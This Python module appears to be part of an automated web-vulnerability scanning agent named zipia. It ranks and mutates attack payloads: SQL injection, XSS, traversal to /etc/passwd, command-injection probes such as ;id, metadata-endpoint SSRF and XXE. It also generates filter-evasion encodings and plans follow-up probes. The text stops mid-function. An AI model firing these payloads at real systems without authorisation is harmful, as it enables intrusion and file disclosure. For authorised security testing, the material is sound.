#!/usr/bin/env python3
"""Adaptive depth layer for zipia (v5).

Implements the five v4 discovery recommendations as deterministic, testable
building blocks with no extra runtime dependencies:

1. Novelty scoring against known payload corpora using a hashed char-trigram
   embedding distance + structural feature coverage, plus an exploration budget.
2. Anomaly assessment and two-tier reasoning escalation (cheap default, deep
   pass only for ambiguous / near-miss anomalies).
3. Response-diff feedback extraction and deterministic feedback-guided
   mutation (including filter-evasion mutations from observed rejections).
4. A lightweight stateful session graph (endpoints, identities, resources,
   response signatures, sequences and data flows).
5. Verification oracles beyond SSRF: multi-sample timing oracle, DOM/static
   and optional headless-browser XSS oracle, concurrent state/race oracle and
   second-order observation oracle.

Everything here is data-driven and conservative: no oracle confirms a finding
without a positive, correlatable observation.
"""
from __future__ import annotations

import hashlib
import html
import json
import math
import os
import re
import statistics
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from html.parser import HTMLParser
from typing import Any, Callable, Dict, Iterable, List, Mapping, Optional, Sequence, Tuple
from urllib.parse import unquote, unquote_plus, urlparse
from agent.encoding import (
    apply_chain_spec,
    augment_payloads_with_encoding,
    encoding_variants_for_feedback,
    generate_encoding_variants,
    summarize_encoding_library,
    url_encode,
)

# ---------------------------------------------------------------------------
# 1. Novelty scoring + exploration budget
# ---------------------------------------------------------------------------
KNOWN_CORPUS_BUILTINS: List[str] = [
    "' OR '1'='1",
    "' OR 1=1--",
    "' OR 1=1#",
    "admin'--",
    "') OR ('1'='1",
    "' UNION SELECT NULL--",
    '" OR ""=""',
    "' AND SLEEP(5)--",
    "1' ORDER BY 1--",
    "' OR 1=2--",
    "{{7*7}}",
    "{{7*'7'}}",
    "${7*7}",
    "<%= 7*7 %>",
    "<script>alert(1)</script>",
    '"><img src=x onerror=alert(1)>',
    "<svg/onload=alert(1)>",
    "javascript:alert(1)",
    "../../../../etc/passwd",
    "....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "/etc/passwd",
    "..\\..\\windows\\win.ini",
    ";id",
    "|id",
    "$(id)",
    "`id`",
    "&& whoami",
    "; cat /etc/passwd",
    "http://169.254.169.254/latest/meta-data/",
    "http://127.0.0.1:80/",
    "file:///etc/passwd",
    '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
    "%0d%0aSet-Cookie:canary=1",
    "__proto__[isAdmin]=true",
    "constructor[prototype][isAdmin]=true",
    '{"$ne":""}',
    '{"$gt":""}',
    "true,$where:'1==1'",
    "0",
    "undefined",
    "null",
    "42*42",
    "{}",
    "!",
    "index.html",
    "admin",
]

FEATURE_PATTERNS: List[Tuple[str, re.Pattern]] = [
    ("quote", re.compile(r"['\"`]|%27|%22", re.I)),
    ("angle", re.compile(r"[<>]|%3c|%3e|&lt;|&gt;", re.I)),
    ("template", re.compile(r"\{\{|\$\{|<%|<%=|#\{|\{%|\$\{", re.I)),
    ("percent", re.compile(r"%[0-9a-fA-F]{2}")),
    ("double_encoded", re.compile(r"%25[0-9a-fA-F]{2}|%u[0-9a-fA-F]{4}", re.I)),
    ("separator", re.compile(r"[;|&]|%3b|%7c|%26|&&|\|\|", re.I)),
    ("comment", re.compile(r"--|/\*|\*/|%23|#", re.I)),
    ("shell", re.compile(r"\$\(|`|\||\$IFS|\$\{IFS\}", re.I)),
    ("traversal", re.compile(r"\.\./|%2e%2e|/etc/passwd|win\.ini|\.\.\\", re.I)),
    ("crlf", re.compile(r"%0d|%0a|%250d|%250a", re.I)),
    ("control", re.compile(r"%0[0-9a-f]|%1[0-9a-f]|%7f", re.I)),
    ("unicode", re.compile(r"\\u[0-9a-fA-F]{4}|&#x?[0-9a-fA-F]+;|[^\x00-\x7f]")),
    ("sqlish", re.compile(r"\b(?:or|and|union|select|sleep|benchmark|waitfor|where|from|order|substr)\b", re.I)),
    ("bracket", re.compile(r"[\[\](){}]")),
    ("backslash", re.compile(r"\\")),
    ("proto", re.compile(r"__proto__|constructor|prototype", re.I)),
    ("json_operator", re.compile(r'"(?:\$ne|\$gt|\$where|\$regex)"', re.I)),
    ("long", re.compile(r".{80,}")),
]

_NOVELTY_DIMS = 256
_VEC_CACHE: Dict[str, Dict[int, float]] = {}


def _decoded(payload: str) -> str:
    cur = str(payload or "")
    for _ in range(2):
        nxt = unquote_plus(unquote(cur))
        if nxt == cur:
            break
        cur = nxt
    return cur


def _trigram_vector(text: str, dims: int = _NOVELTY_DIMS) -> Dict[int, float]:
    """Feature-hashed char-trigram TF vector (deterministic, dependency-free)."""
    key = f"{dims}:{text}"
    cached = _VEC_CACHE.get(key)
    if cached is not None:
        return cached
    low = _decoded(text).lower()
    grams: List[str] = []
    if len(low) < 3:
        grams = [low] if low else []
    else:
        grams = [low[i : i + 3] for i in range(len(low) - 2)]
    counts: Dict[int, float] = {}
    for gram in grams:
        idx = int.from_bytes(hashlib.md5(gram.encode("utf-8", "replace")).digest()[:4], "big") % dims
        counts[idx] = counts.get(idx, 0.0) + 1.0
    norm = math.sqrt(sum(v * v for v in counts.values())) or 1.0
    vec = {k: v / norm for k, v in counts.items()}
    if len(_VEC_CACHE) < 20000:
        _VEC_CACHE[key] = vec
    return vec


def structural_terms(payload: str) -> List[str]:
    text = str(payload or "")
    return [name for name, rx in FEATURE_PATTERNS if rx.search(text)]


def _corpus_lines(seclists_dir: Optional[str] = None, limit: int = 5000) -> Tuple[List[str], List[str]]:
    """Collect a bounded sample of known payloads from builtins + local corpora."""
    payloads: List[str] = list(KNOWN_CORPUS_BUILTINS)
    sources: List[str] = ["builtin_classics"]
    seen = set(p.lower() for p in payloads)
    roots: List[Tuple[str, List[str]]] = []
    try:
        from zipia_wordlists import CATEGORY_FILES, find_seclists_dir

        root = find_seclists_dir(seclists_dir)
        if root:
            rels: List[str] = []
            for items in CATEGORY_FILES.values():
                for rel in items:
                    if rel not in rels:
                        rels.append(rel)
            roots.append((root, rels))
    except Exception:
        pass
    for env_key, rels in (
        ("PAYLOADS_ALL_THE_THINGS_DIR", ["SQL Injection", "XSS Injection", "File Inclusion", "Command Injection", "Server Side Template Injection", "SSRF"]),
        ("PATP_DIR", ["SQL Injection", "XSS Injection", "File Inclusion", "Command Injection", "Server Side Template Injection", "SSRF"]),
    ):
        env_dir = os.environ.get(env_key)
        if env_dir and os.path.isdir(env_dir):
            roots.append((env_dir, rels))
    added = 0
    for root, rels in roots:
        if added >= limit:
            break
        sources.append(root)
        for rel in rels:
            if added >= limit:
                break
            path = os.path.join(root, rel)
            if not os.path.isfile(path):
                continue
            try:
                with open(path, "r", encoding="utf-8", errors="replace") as fh:
                    for i, raw in enumerate(fh):
                        if i > 4000 or added >= limit:
                            break
                        line = raw.strip()
                        if not line or line.startswith("#") or len(line) > 500:
                            continue
                        key = line.lower()
                        if key in seen:
                            continue
                        seen.add(key)
                        payloads.append(line)
                        added += 1
            except OSError:
                continue
    return payloads, sources


PAYLOAD_FAMILY_PATTERNS: List[Tuple[str, re.Pattern]] = [
    ("sqli", re.compile(r"' OR |' OR'|\bunion\b|\bselect\b|\bsleep\s*\(|\bwaitfor\b|sql syntax|'--|--\s*$", re.I)),
    ("xss", re.compile(r"<script|<svg|onerror\s*=|onload\s*=|onfocus\s*=|alert\s*\(|confirm\s*\(|javascript:", re.I)),
    ("ssti", re.compile(r"\{\{.*?\}\}|\$\{.*?\}|<%=?.*?%>|#\{.*?\}", re.I)),
    ("lfi", re.compile(r"\.\./|\.\.\\|/etc/passwd|win\.ini|%2e%2e", re.I)),
    ("cmdi", re.compile(r"\$\([^)]+\)|`[^`]+`|;\s*(?:id|whoami|cat)\b|\|\s*(?:id|whoami|cat)\b", re.I)),
    ("crlf", re.compile(r"%0d%0a|\r\n|%250d%250a", re.I)),
    ("ssrf", re.compile(r"169\.254\.169\.254|127\.0\.0\.1|localhost|metadata\.google|file://", re.I)),
    ("nosql", re.compile(r'"\$ne"|"\$gt"|"\$where"|"\$regex"|\$ne\b|\$gt\b', re.I)),
    ("prototype_pollution", re.compile(r"__proto__|constructor\[prototype\]|prototype\[", re.I)),
    ("open_redirect", re.compile(r"^//|evil\.|redirect=|//evil", re.I)),
    ("polyglot", re.compile(r"\{\{7\*7\}\}.*(?:<svg|<script)|<svg.*\{\{7\*7\}\}|'\"\{\{7\*7\}\}", re.I)),
]

HYBRID_NOVELTY_BONUS_PER_FAMILY = 0.15
HYBRID_NOVELTY_BONUS_CAP = 0.45
POLYGLOT_CANARY = "'\"{{7*7}}${7*7}}<svg/onload=confirm(1)>../../etc/passwd;id"


def payload_families(payload: str) -> List[str]:
    """Return the distinct vulnerability families a single payload spans."""
    text = str(payload or "")
    fams: List[str] = []
    for name, rx in PAYLOAD_FAMILY_PATTERNS:
        if rx.search(text) and name not in fams:
            fams.append(name)
    return fams


def hybrid_novelty_bonus(payload: str) -> Tuple[float, List[str]]:
    """Novelty bonus ``+0.15 * (distinct families - 1)``, capped."""
    fams = payload_families(payload)
    distinct = [f for f in fams if f != "polyglot"] or fams
    if len(distinct) <= 1:
        return 0.0, distinct
    bonus = min(HYBRID_NOVELTY_BONUS_CAP, HYBRID_NOVELTY_BONUS_PER_FAMILY * (len(distinct) - 1))
    return round(bonus, 3), distinct


def polyglot_first_probe(
    payloads: Sequence[Dict[str, Any]],
    *,
    fresh: bool = False,
    url_position: bool = False,
    count: Optional[int] = None,
) -> List[Dict[str, Any]]:
    """Prepend a small multi-family polyglot canary at a fresh injection point."""
    items = [dict(p) for p in (payloads or [])]
    if not fresh:
        return items[:count] if count is not None else items
    canary = POLYGLOT_CANARY.replace(" ", "%20") if url_position else POLYGLOT_CANARY
    if any(str(p.get("payload") or "") == canary for p in items):
        return items[:count] if count is not None else items
    probe = {
        "payload": canary,
        "category": "polyglot",
        "technique": "polyglot-first multi-family canary",
        "rationale": "fresh injection point: first probe spans xss/ssti/lfi/cmdi",
        "families": ["xss", "ssti", "lfi", "cmdi"],
    }
    items.insert(0, probe)
    # Derive encoded polyglot variants from this fresh canary so encoding
    # bypasses participate in the normal per-round exploration budget.
    try:
        existing = {str(p.get("payload") or "") for p in items}
        encoded = generate_encoding_variants(
            [{"payload": canary, "category": "polyglot"}],
            count=2,
            url_position=url_position,
            avoid=existing,
        )
        for variant in encoded:
            if count is not None and count > 0 and len(items) >= count:
                break
            variant = dict(variant)
            variant["parent_payload"] = canary
            variant["technique"] = "polyglot-first encoded probe: " + str(variant.get("technique") or "")
            items.append(variant)
    except Exception:
        pass
    if count is not None and count > 0:
        items = items[:count]
    return items


class NoveltyScorer:
    """Deterministic approximate embedding-distance novelty scorer."""

    def __init__(self, corpus: Optional[Iterable[str]] = None, sources: Optional[List[str]] = None):
        self.sources = list(sources or ["builtin_classics"])
        corpus_list = [str(x) for x in (corpus if corpus is not None else KNOWN_CORPUS_BUILTINS)]
        self.corpus_size = len(corpus_list)
        self.known = {p.strip().lower() for p in corpus_list if p.strip()}
        self.known_decoded = {_decoded(p).strip().lower() for p in corpus_list if p.strip()}
        acc: Dict[int, float] = {}
        vectors = 0
        for p in corpus_list[:6000]:
            vec = _trigram_vector(p)
            if not vec:
                continue
            vectors += 1
            for k, v in vec.items():
                acc[k] = acc.get(k, 0.0) + v
        norm = math.sqrt(sum(v * v for v in acc.values())) or 1.0
        self.centroid = {k: v / norm for k, v in acc.items()}
        self.vectors_indexed = vectors

    def score(self, payload: str) -> Dict[str, Any]:
        text = str(payload or "")
        low = text.strip().lower()
        dec_low = _decoded(text).strip().lower()
        vec = _trigram_vector(text)
        cosine = 0.0
        if vec and self.centroid:
            cosine = sum(v * self.centroid.get(k, 0.0) for k, v in vec.items())
        cosine = max(0.0, min(1.0, cosine))
        terms = structural_terms(text)
        # Outside the corpus centroid + lexical novelty combines with structural
        # syntax diversity so plain words do not look novel just because they are
        # short/uncommon.
        distance = max(0.0, min(1.0, 1.0 - cosine))
        structure = min(1.0, len(terms) / 5.0)
        score = 0.72 * distance + 0.28 * structure
        if not terms:
            # Plain words/identifiers are not "novel payloads" even when their
            # trigram centroid distance is high.
            score = min(score, 0.35)
        in_known = bool(low and (low in self.known or dec_low in self.known_decoded))
        if in_known:
            score = min(score, 0.25)
        bonus, families = hybrid_novelty_bonus(text)
        score = min(1.0, score + bonus)
        score = round(max(0.0, min(1.0, score)), 3)
        return {
            "score": score,
            "cosine": round(cosine, 3),
            "in_known_corpus": in_known,
            "structural_terms": terms,
            "families": families,
            "hybrid_bonus": bonus,
            "hybrid": len(families) > 1,
            "high_novelty": score >= NOVELTY_HIGH_THRESHOLD,
        }


NOVELTY_HIGH_THRESHOLD = 0.55


def build_novelty_scorer(
    seclists_dir: Optional[str] = None,
    corpus_limit: int = 5000,
) -> NoveltyScorer:
    corpus, sources = _corpus_lines(seclists_dir, limit=max(0, int(corpus_limit)))
    return NoveltyScorer(corpus=corpus, sources=sources)


def annotate_payloads(
    payloads: Iterable[Dict[str, Any]],
    scorer: Optional[NoveltyScorer],
) -> List[Dict[str, Any]]:
    out: List[Dict[str, Any]] = []
    for p in payloads or []:
        item = dict(p)
        if scorer is not None and item.get("payload"):
            rec = scorer.score(str(item["payload"]))
            item["novelty_score"] = rec["score"]
            item["novelty"] = {
                "score": rec["score"],
                "in_known_corpus": rec["in_known_corpus"],
                "structural_terms": rec["structural_terms"][:8],
                "families": rec.get("families") or [],
                "hybrid_bonus": rec.get("hybrid_bonus", 0.0),
                "high_novelty": rec["high_novelty"],
            }
        out.append(item)
    return out


def _url_safe_payload(payload: str, url_position: bool) -> str:
    payload = payload.replace("\r", "").replace("\n", "").strip()
    if url_position:
        payload = payload.replace(" ", "%20").replace("#", "%23")
    return payload


def synthetic_novel_payloads(
    seeds: Optional[Iterable[Dict[str, Any]]] = None,
    count: int = 8,
    url_position: bool = True,
) -> List[Dict[str, Any]]:
    """Generate high-novelty parser-differential variants from seed payloads.

    These are deliberately non-destructive, single-line mutation combinations
    (double encoding, comment/keyword splitting, mixed separators) that are
    unlikely to appear verbatim in static wordlists.
    """
    out: List[Dict[str, Any]] = []
    seen: set = set()

    def add(
        payload: str,
        category: str,
        technique: str,
        parent: str = "",
        extra: Optional[Dict[str, Any]] = None,
    ) -> None:
        p = _url_safe_payload(payload, url_position)
        if not p or p in seen:
            return
        seen.add(p)
        record: Dict[str, Any] = {
            "payload": p,
            "category": category,
            "technique": technique,
            "rationale": "high-novelty exploration variant",
            "parent_payload": parent,
            "mutation": "exploration_budget",
        }
        if extra:
            record.update(extra)
        out.append(record)

    base = [
        ("%2527%2520OR%2520%25271%2527%253D%25271", "sqli", "double-encoded quoted tautology"),
        ("%27%2F%2A%21OR%2A%2F%201%3D1--", "sqli", "inline-comment keyword split"),
        ("%27%2509OR%25091%253D1--", "sqli", "double-encoded tab whitespace"),
        ("%253Csvg%252Fonload%253Dconfirm%25281%2529%253E", "xss", "double-encoded svg handler"),
        ("%22%20autofocus%20onfocus%3Dalert%281%29%20x%3D%22", "xss", "attribute-breakout autofocus handler"),
        ("%7B%7B7%2A%277%27%7D%7D", "ssti", "template string-multiplication canary"),
        ("%24%7B%7B7%2A7%7D%7D", "ssti", "nested template expression canary"),
        ("%252e%252e%252f%252e%252e%252fetc%252fpasswd", "lfi", "double-encoded traversal"),
        ("....%2f....%2f....%2fetc%2fpasswd", "lfi", "mixed dot-segment traversal"),
        ("%3B%24%7BIFS%7Did%3B", "cmdi", "IFS whitespace command separator"),
        ("%7C%24%7BIFS%7Dwhoami", "cmdi", "IFS pipe command separator"),
        ("%250d%250aX-Forwarded-Canary%3A%201", "crlf", "double-encoded CRLF header"),
        ("%7B%22%24regex%22%3A%22.%2A%22%7D", "nosqli", "NoSQL operator regex probe"),
        ("__proto__.isAdmin%3Dtrue", "prototype_pollution", "prototype dotted setter probe"),
        ("%2F%2Fevil.example%2F%252F%252Ftarget", "open_redirect", "protocol-relative double slash"),
    ]
    seeds_list = [s for s in (seeds or []) if isinstance(s, dict) and s.get("payload")]
    # Keep a short hardcoded seed prefix, then derive encoding variants from
    # the caller's actual payloads before topping up with remaining classics.
    for payload, category, technique in base[: max(1, count // 2)]:
        add(payload, category, technique)
        if len(out) >= count:
            return out[:count]
    for seed in seeds_list:
        if len(out) >= count:
            break
        raw = str(seed.get("payload") or "")
        if not raw:
            continue
        cat = str(seed.get("category") or "generic")
        try:
            variants = generate_encoding_variants(
                [seed],
                count=max(1, count - len(out)),
                url_position=url_position,
                avoid=seen,
                max_per_seed=2,
            )
        except Exception:
            variants = []
        for variant in variants:
            if len(out) >= count:
                break
            extra = {
                "parent_payload": variant.get("parent_payload") or raw,
                "mutation": "encoding_variant",
                "encoding": variant.get("encoding"),
                "rationale": variant.get("rationale") or "high-novelty exploration variant",
            }
            add(
                str(variant.get("payload") or ""),
                str(variant.get("category") or cat),
                str(variant.get("technique") or "encoding variant"),
                raw,
                extra=extra,
            )
        if len(out) >= count:
            break
        if "%" in raw:
            add(raw.replace("%", "%25"), cat, "double-percent re-encoding variant", raw)
        else:
            add(raw + "%20%2F%2Aprobe%2A%2F", cat, "inline comment suffix variant", raw)
    for payload, category, technique in base[max(1, count // 2):]:
        if len(out) >= count:
            break
        add(payload, category, technique)
    return out[:count]


def ensure_exploration_budget(
    payloads: List[Dict[str, Any]],
    scorer: Optional[NoveltyScorer],
    budget: float = 0.25,
    url_position: bool = True,
) -> Tuple[List[Dict[str, Any]], Dict[str, Any]]:
    """Ensure at least `budget` of payloads are high-novelty without dropping canaries.

    Existing payloads are kept; only the lowest-novelty duplicate-category
    entries are replaced when the budget is short.
    """
    items = [dict(p) for p in payloads or []]
    if scorer is None or not items:
        return items, {"budget": budget, "target": 0, "high_novelty": 0, "replaced": 0}
    items = annotate_payloads(items, scorer)
    target = max(1, int(math.ceil(len(items) * max(0.0, min(1.0, budget))))) if budget > 0 else 0
    high = sum(1 for p in items if p.get("novelty", {}).get("high_novelty"))
    replaced = 0
    if high < target:
        existing = {str(p.get("payload")) for p in items}
        candidates = synthetic_novel_payloads(seeds=items, count=max(target - high + 4, 8), url_position=url_position)
        candidates = annotate_payloads(candidates, scorer)
        candidates = [c for c in candidates if c["payload"] not in existing and c.get("novelty", {}).get("high_novelty")]
        candidates.sort(key=lambda c: c.get("novelty_score", 0.0), reverse=True)
        for cand in candidates:
            if high >= target:
                break
            # Replace the lowest-novelty payload whose category still has a
            # representative, so coverage class breadth is preserved.
            cat_counts: Dict[str, int] = {}
            for p in items:
                cat_counts[str(p.get("category"))] = cat_counts.get(str(p.get("category")), 0) + 1
            ranked = sorted(
                range(len(items)),
                key=lambda i: (float(items[i].get("novelty_score", 0.0) or 0.0), i),
            )
            swap_idx = None
            for i in ranked:
                if items[i].get("novelty", {}).get("high_novelty"):
                    continue
                cat = str(items[i].get("category"))
                if cat_counts.get(cat, 0) > 1 or len(items) <= 1:
                    swap_idx = i
                    break
            if swap_idx is None:
                break
            old = items[swap_idx]
            cand = dict(cand)
            if not cand.get("parent_payload"):
                cand["parent_payload"] = old.get("payload", "")
            # Keep the original category for coverage accounting when it is a
            # real vulnerability class; retain mutation metadata.
            if old.get("category") and old.get("category") not in ("generic", "seclists", "wordlist-custom"):
                cand["category"] = old["category"]
                cand["technique"] = f"high-novelty exploration variant ({old.get('technique') or 'parser differential'})"
            else:
                cand["parent_payload"] = old.get("payload", "")
            items[swap_idx] = cand
            existing.add(cand["payload"])
            high += 1
            replaced += 1
    return items, {
        "budget": round(float(budget), 3),
        "target": target,
        "high_novelty": high,
        "replaced": replaced,
        "ratio": round(high / max(1, len(items)), 3),
    }


def novelty_summary(
    payloads: Iterable[Dict[str, Any]],
    scorer: Optional[NoveltyScorer],
    budget: float = 0.25,
    extra: Optional[Dict[str, Any]] = None,
) -> Dict[str, Any]:
    scored = []
    for p in payloads or []:
        if scorer is not None and p.get("payload"):
            rec = scorer.score(str(p["payload"]))
            scored.append((rec["score"], rec["high_novelty"], rec["in_known_corpus"]))
        elif "novelty_score" in p:
            s = float(p.get("novelty_score") or 0.0)
            scored.append((s, s >= NOVELTY_HIGH_THRESHOLD, bool((p.get("novelty") or {}).get("in_known_corpus"))))
    if not scored:
        return {"corpus_size": scorer.corpus_size if scorer else 0, "sources": scorer.sources if scorer else [], "budget": budget}
    vals = [s for s, _, _ in scored]
    high = sum(1 for _, h, _ in scored if h)
    known = sum(1 for _, _, k in scored if k)
    out = {
        "corpus_size": scorer.corpus_size if scorer else 0,
        "sources": scorer.sources if scorer else [],
        "payloads_scored": len(scored),
        "mean_score": round(sum(vals) / len(vals), 3),
        "median_score": round(statistics.median(vals), 3),
        "max_score": round(max(vals), 3),
        "min_score": round(min(vals), 3),
        "high_novelty": high,
        "high_novelty_ratio": round(high / len(scored), 3),
        "in_known_corpus": known,
        "exploration_budget": round(float(budget), 3),
        "budget_met": (high / len(scored)) >= budget if budget > 0 else True,
        "measure": "hashed_char_trigram_cosine_distance + structural_syntax_coverage",
    }
    if extra:
        out.update(extra)
    return out


# ---------------------------------------------------------------------------
# 2. Anomaly assessment + escalation policy
# ---------------------------------------------------------------------------
HIGH_PRECISION_SIGNALS = {
    "directory_listing_detected",
    "private_key_material",
    "sensitive_credential_material",
    "possible_lfi_file_content",
    "possible_command_injection_uid",
    "possible_unescaped_xss_reflection",
    "possible_open_redirect_location",
    "possible_crlf_header_injection",
    "possible_ssrf_metadata_response",
}


def _signal_family(sig: str) -> str:
    if sig.startswith("sql_error_signature"):
        return "sqli"
    if sig.startswith("possible_template_math_eval"):
        return "ssti"
    if sig.startswith("possible_unescaped_xss") or "xss" in sig:
        return "xss"
    if "lfi" in sig:
        return "lfi"
    if "command" in sig or "uid" in sig:
        return "cmdi"
    if "redirect" in sig:
        return "redirect"
    if "crlf" in sig:
        return "crlf"
    if "ssrf" in sig:
        return "ssrf"
    return sig


def _hit_explained(hit: Dict[str, Any], findings: Sequence[Dict[str, Any]]) -> bool:
    """Whether existing confirmed findings already explain this anomaly family."""
    if not findings:
        return False
    sig_fams = {_signal_family(s) for s in (hit.get("signals") or [])}
    cats = {str(f.get("category") or "").lower().replace(" ", "_") for f in findings}
    if "sql_injection" in cats:
        cats.add("sqli")
    if any(x in cats for x in ("info_disclosure", "infodisclosure")):
        cats.add("information_disclosure")
    for fam in sig_fams:
        if fam in cats:
            return True
        if fam == "sqli" and ({"sqli", "sql_injection", "information_disclosure"} & cats):
            return True
        if fam == "info" and "information_disclosure" in cats:
            return True
    # A clean-signal hit with no new signal but status/shape matching a known
    # finding family is still not automatically explained unless its payload
    # category is already covered.
    return False


# ---------------------------------------------------------------------------
# 2b. Curiosity engine: deterministic signal-adjacency follow-ups
# ---------------------------------------------------------------------------
SIGNAL_ADJACENCY: Dict[str, List[str]] = {
    "reflection": ["xss", "ssti", "crlf", "redirect"],
    "xss": ["ssti", "crlf", "redirect"],
    "sqli": ["nosql", "orm"],
    "sql_error": ["nosql", "orm"],
    "timing": ["ssrf", "cmdi", "race"],
    "ssti": ["xss", "crlf"],
    "lfi": ["ssrf", "xss", "cmdi"],
    "cmdi": ["ssrf", "lfi"],
    "ssrf": ["open_redirect", "lfi", "xxe"],
    "crlf": ["xss", "redirect"],
    "nosql": ["sqli", "orm"],
    "redirect": ["xss", "crlf"],
    "open_redirect": ["xss", "crlf"],
    "race": ["authz", "ssrf"],
    "authz": ["idor", "race"],
    "info": ["authz", "xss", "sqli"],
}

FAMILY_CANARIES: Dict[str, List[Tuple[str, str, str]]] = {
    "nosql": [('{"$ne":null}', "nosqli", "nosql operator probe"), ('{"$gt":""}', "nosqli", "nosql gt probe")],
    "orm": [("' OR 1=1--", "sqli", "ORM query breakout"), ('" OR "1"="1', "sqli", "ORM quoted breakout")],
    "xss": [("<svg/onload=confirm(1)>", "xss", "svg handler canary"), ("'><img src=x onerror=confirm(1)>", "xss", "attribute breakout")],
    "ssti": [("{{7*7}}", "ssti", "template math canary"), ("${7*7}", "ssti", "nested template canary")],
    "crlf": [("%0d%0aX-Zipia-Canary: 1", "crlf", "crlf header canary")],
    "open_redirect": [("//evil.example/", "open_redirect", "protocol-relative redirect"), ("https://evil.example/", "open_redirect", "absolute redirect")],
    "redirect": [("//evil.example/", "open_redirect", "protocol-relative redirect"), ("https://evil.example/", "open_redirect", "absolute redirect")],
    "lfi": [("../../../../etc/passwd", "lfi", "path traversal canary"), ("....//....//etc/passwd", "lfi", "mixed traversal canary")],
    "cmdi": [(";id", "cmdi", "command separator canary"), ("$(id)", "cmdi", "command substitution canary")],
    "ssrf": [("http://169.254.169.254/latest/meta-data/", "ssrf", "metadata target"), ("http://127.0.0.1:80/", "ssrf", "loopback target")],
    "race": [("1", "race", "concurrent state canary")],
    "authz": [("1", "authz", "cross-identity resource check")],
    "idor": [("1", "authz", "object id differential"), ("2", "authz", "object id differential")],
    "xxe": [('<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><x>&xxe;</x>', "xxe", "xxe entity canary")],
    "sqli": [("' OR '1'='1' --", "sqli", "quoted tautology"), ("'\"", "sqli", "quote error probe")],
}


def signal_trigger_families(
    signals: Optional[Iterable[Any]] = None,
    reasons: Optional[Iterable[Any]] = None,
) -> List[str]:
    """Map raw anomaly signals/reasons to adjacency-table trigger families."""
    triggers: List[str] = []

    def add(name: str) -> None:
        if name and name not in triggers:
            triggers.append(name)

    tokens = [str(s or "").lower() for s in (signals or [])] + [str(r or "").lower() for r in (reasons or [])]
    for sig in tokens:
        if not sig:
            continue
        if "reflect" in sig or "unescaped_xss" in sig or sig == "xss":
            add("reflection")
        if "sql_error" in sig or "sqli" in sig or "sql syntax" in sig:
            add("sql_error")
        if "timing" in sig or "sleep(" in sig or "time_based" in sig:
            add("timing")
        if "template_math_eval" in sig or "ssti" in sig:
            add("ssti")
        if "lfi" in sig or "traversal" in sig:
            add("lfi")
        if "command_injection" in sig or "uid" in sig or "cmdi" in sig:
            add("cmdi")
        if "redirect" in sig:
            add("open_redirect")
        if "crlf" in sig or "header_injection" in sig:
            add("crlf")
        if "ssrf" in sig:
            add("ssrf")
        if "nosql" in sig:
            add("nosql")
        if "race" in sig or "toctou" in sig:
            add("race")
        if "authz" in sig or "idor" in sig or "bola" in sig:
            add("authz")
        if sig in ("info", "information_disclosure", "info_disclosure"):
            add("info")
    # Signal families already in canonical form (e.g. caller passes ["reflection"]).
    for raw in tokens:
        if raw in SIGNAL_ADJACENCY:
            add(raw)
    return triggers


def signal_adjacency(signals: Optional[Iterable[Any]] = None, reasons: Optional[Iterable[Any]] = None) -> List[str]:
    """Return deterministic adjacent families for observed signals/reasons."""
    out: List[str] = []
    for trigger in signal_trigger_families(signals, reasons):
        for fam in SIGNAL_ADJACENCY.get(trigger, []):
            if fam != trigger and fam not in out:
                out.append(fam)
    return out


def _tried_set(tried_families: Optional[Iterable[Any]]) -> set:
    tried: set = set()
    for item in tried_families or []:
        if isinstance(item, dict):
            for key in ("dedupe_key", "adjacent_family", "family", "signal_family"):
                if item.get(key):
                    tried.add(str(item.get(key)).lower())
            continue
        text = str(item or "").strip().lower()
        if not text:
            continue
        tried.add(text)
        if ":" in text:
            tried.add(text.rsplit(":", 1)[-1])
    return tried


def plan_cross_category_follow_up(
    signals: Optional[Iterable[Any]] = None,
    reasons: Optional[Iterable[Any]] = None,
    *,
    tried_families: Optional[Iterable[Any]] = None,
    existing_keys: Optional[Iterable[Any]] = None,
    limit: int = 6,
) -> List[Dict[str, Any]]:
    """Emit deterministic ``cross_category_follow_up`` intent specs.

    Capped by exhaustion of each trigger's adjacent-family list: once every
    adjacent family has been tried/queued, no further follow-ups are emitted.
    """
    triggers = signal_trigger_families(signals, reasons)
    tried = _tried_set(tried_families) | _tried_set(existing_keys)
    out: List[Dict[str, Any]] = []
    max_items = max(0, int(limit or 0))
    for trigger in triggers:
        for family in SIGNAL_ADJACENCY.get(trigger, []):
            if len(out) >= max_items:
                return out
            if family == trigger:
                continue
            key = f"cross-category:{trigger}:{family}".lower()
            if key in tried or family.lower() in tried:
                continue
            canaries = FAMILY_CANARIES.get(family, [])
            out.append(
                {
                    "type": "cross_category_follow_up",
                    "action": "cross_category_follow_up",
                    "cross_category_follow_up": True,
                    "signal_family": trigger,
                    "adjacent_family": family,
                    "family": family,
                    "category": family,
                    "rationale": f"{trigger} signal is adjacent to {family}; test the adjacent family",
                    "dedupe_key": key,
                    "payloads": list(canaries[:3]),
                }
            )
    return out


def curiosity_exhausted(
    signals: Optional[Iterable[Any]] = None,
    reasons: Optional[Iterable[Any]] = None,
    *,
    tried_families: Optional[Iterable[Any]] = None,
    existing_keys: Optional[Iterable[Any]] = None,
) -> bool:
    """True when observed signals exist and every adjacent family has been tried."""
    triggers = signal_trigger_families(signals, reasons)
    if not triggers:
        return False
    return not plan_cross_category_follow_up(
        signals,
        reasons,
        tried_families=tried_families,
        existing_keys=existing_keys,
        limit=1,
    )


class CuriosityTracker:
    """Small deterministic tracker for signal-adjacency curiosity bounds."""

    def __init__(self, tried_families: Optional[Iterable[Any]] = None) -> None:
        self.tried: List[str] = []
        for item in tried_families or []:
            self.record_tried(item)

    def record_tried(self, item: Any) -> None:
        text = str(item or "").strip().lower()
        if text and text not in self.tried:
            self.tried.append(text)

    def next_followups(
        self,
        signals: Optional[Iterable[Any]] = None,
        reasons: Optional[Iterable[Any]] = None,
        *,
        limit: int = 6,
    ) -> List[Dict[str, Any]]:
        return plan_cross_category_follow_up(
            signals,
            reasons,
            tried_families=self.tried,
            limit=limit,
        )

    def exhausted(self, signals: Optional[Iterable[Any]] = None, reasons: Optional[Iterable[Any]] = None) -> bool:
        return curiosity_exhausted(signals, reasons, tried_families=self.tried)

    def to_dict(self) -> Dict[str, Any]:
        return {"tried_families": list(self.tried)}


def assess_anomalies(
    enriched: Iterable[Dict[str, Any]],
    baseline: Dict[str, Any],
